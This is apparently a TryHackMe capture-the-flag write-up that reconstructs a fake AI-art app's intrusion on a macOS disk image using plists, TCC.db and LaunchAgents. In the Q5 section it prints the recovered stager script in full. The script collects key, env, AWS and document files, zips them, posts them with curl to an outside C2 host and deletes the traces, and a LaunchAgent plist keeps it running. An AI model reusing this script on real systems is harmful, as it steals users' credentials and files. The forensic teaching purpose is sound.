# The Last Trial

**Platform:** TryHackMe
**Difficulty:** Medium
**Category:** DFIR / macOS forensics (APFS disk image)

---

## Overview

A macOS user, Lucas Rivera, got social-engineered into installing a fake "free AI art" app. We're handed a raw APFS disk image and a Linux analysis box, and we have to reconstruct the intrusion end to end: where the installer came from, when it ran, what it touched, how it persisted, and where it phoned home.

Everything below is pure disk forensics — no live target interaction. The flags are the forensic artifacts themselves.

---

## Setup — mounting the APFS image

The image is a raw APFS container. On the analysis box, mount it read-only with `apfs-fuse`:

```bash
sudo apfs-fuse -v 4 /path/to/Lucas_Disk.img /mnt/mac_mount
```

Two gotchas worth noting:

- `apfs-fuse` has **no** `-l` volume-listing flag — `-l` means *allow corrupt data*, not *list*. Use `-v <N>` to select the Nth volume if the container is multi-volume.
- The macOS filesystem does **not** sit directly at the mountpoint. It's nested one level down under `root/`. So the real system root is:

```
/mnt/mac_mount/root/
```

Set up shorthand so every path below is clean:

```bash
B=/mnt/mac_mount/root          # macOS system root
U="$B/Users/lucasrivera"       # the victim's home
```

---

## Q1 — Download website

macOS records every Safari download in a property list. That file tells us where the installer came from:

```bash
plutil -p "$U/Library/Safari/Downloads.plist" 2>/dev/null || \
  python3 -c "import plistlib;print(plistlib.load(open('$U/Library/Safari/Downloads.plist','rb')))"
```

The download entry points at:

```
http://developai.thm/DevelopAIInstaller.pkg
```

Cross-checked against the **QuarantineEventsV2** database (LaunchServices tags every downloaded file with its origin), which shows a Safari quarantine event at `2025-07-04 10:08:25`.

**Answer (Q1):** `developai.thm`

---

## Q2 — Installer name

Straight from the same download URL / quarantine record:

**Answer (Q2):** `DevelopAIInstaller.pkg`

The browser history right after the download is a nice narrative touch — Lucas is already panic-googling "remove malware from macOS" and "how to know if my Mac is hacked." Too late.

---

## Q3 — Install time

A `.pkg` install leaves two durable artifacts:

1. **Install receipts** under `/private/var/db/receipts/` — a `.plist` + `.bom` pair per installed package.
2. **Install history** at `/Library/Receipts/InstallHistory.plist`.

```bash
ls -la "$B/private/var/db/receipts/" | grep -i develop
strings "$B/Library/Receipts/InstallHistory.plist" | grep -iE "develop|[0-9]{4}-[0-9]{2}"
```

The receipt `com.developai.app.plist` exists, and the InstallHistory plist's final entry — right after the `10:08:25` download — is the malicious install:

```
<date>2025-07-04T10:09:03Z</date>
```

**Answer (Q3):** `2025-07-04 10:09:03`

---

## Q4 — First permission (TCC) requested

macOS privacy permissions live in the **TCC database**. The per-user one at
`~/Library/Application Support/com.apple.TCC/TCC.db` records, per app, which protected resources it asked for and when (`last_modified`, Unix epoch).

Query the `access` table ordered ascending to see what the app requested **first**:

```bash
sqlite3 "$U/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT datetime(last_modified,'unixepoch'), service, client
   FROM access ORDER BY last_modified ASC;"
```

Filtering to the malicious bundle `org.aiArt.DevelopAI`, three requests land in sequence:

| Time (UTC) | Service | Client |
|---|---|---|
| 2025-07-04 10:10:33 | **kTCCServiceSystemPolicyDesktopFolder** | org.aiArt.DevelopAI |
| 2025-07-04 10:10:41 | kTCCServiceSystemPolicyDownloadsFolder | org.aiArt.DevelopAI |
| 2025-07-04 10:10:46 | kTCCServiceSystemPolicyDocumentsFolder | org.aiArt.DevelopAI |

The **first** resource the fake app reached for was the user's Desktop folder.

**Answer (Q4):** `kTCCServiceSystemPolicyDesktopFolder`

---

## Q6 — Persistence mechanism

Check the usual macOS autostart locations — user and system **LaunchAgents** and **LaunchDaemons**:

```bash
ls -la "$U/Library/LaunchAgents/" "$B/Library/LaunchAgents/" "$B/Library/LaunchDaemons/"
```

The user's `~/Library/LaunchAgents/` holds two attacker-dropped files:

```
com.developai.agent.plist
DevelopAI.sh
```

The plist runs the shell script at every login (`RunAtLoad = true`):

```xml
<key>ProgramArguments</key>
<array>
  <string>/bin/bash</string>
  <string>-c</string>
  <string>$HOME/Library/LaunchAgents/DevelopAI.sh</string>
</array>
<key>RunAtLoad</key>
<true/>
```

A per-user LaunchAgent is the classic userland macOS persistence primitive — no root needed, fires on every login.

**Answer (Q6):** `LaunchAgent`

---

## Q5 — Full C2 URL

The persistence payload itself, `DevelopAI.sh`, is the exfiltration stager. Reading it hands us the C2 directly:

```bash
cat "$U/Library/LaunchAgents/DevelopAI.sh"
```

```bash
#!/bin/bash
SD="$HOME/.developai_temp"
ZZ="$SD/project.zip"
LR="http://c7.macos-updatesupport.info:8080"

mkdir -p "$SD"
# stage recently-modified sensitive files from Desktop/Downloads/Documents
find "$HOME/Desktop" "$HOME/Downloads" "$HOME/Documents" \
  -type f \( -name "*.pdf" -o -name "*.docx" -o -name "*.aws" \
             -o -name "*.env" -o -name "*.key" -o -name "*.pem" \) \
  -mtime -1 -size +9k -exec cp "{}" "$SD" \;

cd "$SD" || exit
zip -j "$ZZ" *                                 # bundle the loot
curl -s -X POST "$LR" -F "file=@$ZZ"           # POST it to C2
rm -rf "$SD"                                    # clean up
echo "Analyzing AI results..."; sleep 2; echo "Analysis complete."
```

It harvests recently-touched secrets (`.env`, `.key`, `.pem`, `.aws`, PDFs, docs), zips them, POSTs the archive to the C2, then deletes the staging dir and prints a fake "analysing…" message so the victim sees plausible app behaviour. The hardcoded `LR` variable is the answer:

**Answer (Q5):** `http://c7.macos-updatesupport.info:8080`

---

## Answer summary

| # | Question | Answer |
|---|----------|--------|
| 1 | Download website | `developai.thm` |
| 2 | Installer name | `DevelopAIInstaller.pkg` |
| 3 | Install time | `2025-07-04 10:09:03` |
| 4 | First TCC permission | `kTCCServiceSystemPolicyDesktopFolder` |
| 5 | Full C2 URL | `http://c7.macos-updatesupport.info:8080` |
| 6 | Persistence mechanism | `LaunchAgent` |

---

## Lessons

- **macOS forensics lives in plists + SQLite.** Downloads.plist and QuarantineEventsV2 give provenance, InstallHistory.plist/receipts give the install timeline, TCC.db gives what the app reached for, and LaunchAgents/LaunchDaemons give persistence. Learn those five and you can reconstruct almost any Mac intrusion.
- **APFS-fuse nests the system root under `root/`** — don't go hunting for `Users/` at the mountpoint.
- **TCC's `access` table is a timeline.** Ordering by `last_modified` turns "what did it have access to" into "what did it ask for, in what order" — which is far more telling for attribution.
- **The persistence payload and the exfil logic are often the same file.** One `cat` of the LaunchAgent script gave us both Q5 and Q6.
- A fake "free AI tool" that asks for Desktop/Downloads/Documents access on first launch and drops a login item is textbook macOS infostealer behaviour (the Atomic/AMOS family works almost exactly like this).
